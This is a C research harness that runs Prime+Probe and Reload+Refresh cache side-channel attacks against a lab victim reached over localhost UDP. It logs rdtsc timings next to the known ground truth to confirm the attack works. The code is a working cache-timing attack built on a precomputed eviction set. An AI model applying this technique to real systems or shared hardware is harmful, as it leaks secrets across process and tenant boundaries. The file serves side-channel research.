/* Verified Prime+Probe and Reload+Refresh against a known (slice,set).
 *
 *   ./w_sc_verified <pp|rr> <evset_offsets.txt> <nsamples>
 *
 * The eviction set is 20 lines that all map to the SAME (slice,set) as the
 * target line, built offline with the recovered 12-chain slice hash.  The
 * victim (sender_sync) touches libT:cT[1350] when the UDP packet value is
 * above its threshold, so the ground truth of every sample is known here.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <poll.h>
#include <time.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "T.h"

#define IMG "/mnt/hugetlbfs/evset.img"
#define SIZE (128UL << 20)
#define NSET 20
#define THRESHOLD 10000          /* same as sender_sync */
#define PACKET_SIZE 24

static inline unsigned long rdtsc(void) {
    unsigned lo, hi;
    __asm__ volatile("rdtsc" : "=a"(lo), "=d"(hi));
    return ((unsigned long)hi << 32) | lo;
}

int main(int argc, char **argv) {
    if (argc < 4) {
        fprintf(stderr, "usage: %s <pp|rr> <offsets> <nsamples>\n", argv[0]);
        return 1;
    }
    int mode_pp = strcmp(argv[1], "pp") == 0;
    int n = atoi(argv[3]);
    long int *target = (long int *)get_address_table(1350);

    int fd = open(IMG, O_RDWR);
    if (fd < 0) { perror("open " IMG); return 1; }
    unsigned char *base = mmap(NULL, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { perror("mmap"); return 1; }

    long int *set[NSET];
    FILE *ef = fopen(argv[2], "r");
    if (!ef) { perror("offsets"); return 1; }
    char line[64];
    int k = 0;
    while (k < NSET && fgets(line, sizeof line, ef))
        set[k++] = (long int *)(base + strtoul(line, NULL, 16));
    fclose(ef);
    if (k != NSET) { fprintf(stderr, "need %d offsets, got %d\n", NSET, k); return 1; }

    int s = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in srv = {0};
    srv.sin_family = AF_INET;
    srv.sin_port = htons(10000);
    inet_aton("127.0.0.1", &srv.sin_addr);
    struct timeval tv = {0, 20000};
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);

    char pkt[PACKET_SIZE], resp[PACKET_SIZE];
    volatile unsigned long acc = 0;
    int logged = 0;
    unsigned long good = 0, bad = 0;

    for (int i = 0; i < n; i++) {
        /* prime / refresh: fill the set, evicting the target line */
        if (!getenv("SKIP_PRIME"))
            for (int j = 0; j < NSET; j++) acc += *set[j];
        __asm__ volatile("mfence" ::: "memory");

        uint64_t value = (uint64_t)(rand() % (2 * THRESHOLD));
        memset(pkt, 'A', PACKET_SIZE);
        memcpy(pkt + PACKET_SIZE - 8, &value, 8);
        int truth = value > THRESHOLD;

        sendto(s, pkt, PACKET_SIZE, 0, (struct sockaddr *)&srv, sizeof srv);
        struct pollfd p = {.fd = s, .events = POLLIN};
        if (poll(&p, 1, 20) > 0) recv(s, resp, PACKET_SIZE, 0);
        __asm__ volatile("mfence" ::: "memory");

        unsigned long t;
        if (mode_pp) {
            /* probe: time the whole set; one evicted line makes it much slower */
            unsigned long t0 = rdtsc();
            __asm__ volatile("lfence" ::: "memory");
            for (int j = 0; j < NSET; j++) acc += *set[j];
            __asm__ volatile("lfence" ::: "memory");
            t = rdtsc() - t0;
        } else {
            /* reload: read the target without flushing it */
            unsigned long t0 = rdtsc();
            __asm__ volatile("lfence" ::: "memory");
            acc += *target;
            __asm__ volatile("lfence" ::: "memory");
            t = rdtsc() - t0;
        }

        if (i >= 200) {
            if (mode_pp) {
                if (truth) good += (t > 900); else bad += (t > 900);
            }
            printf("%d %d %lu\n", i, truth, t);
            logged++;
        }
    }
    fprintf(stderr, "logged %d\n", logged);
    (void)good; (void)bad;
    munmap(base, SIZE);
    close(fd);
    return 0;
}
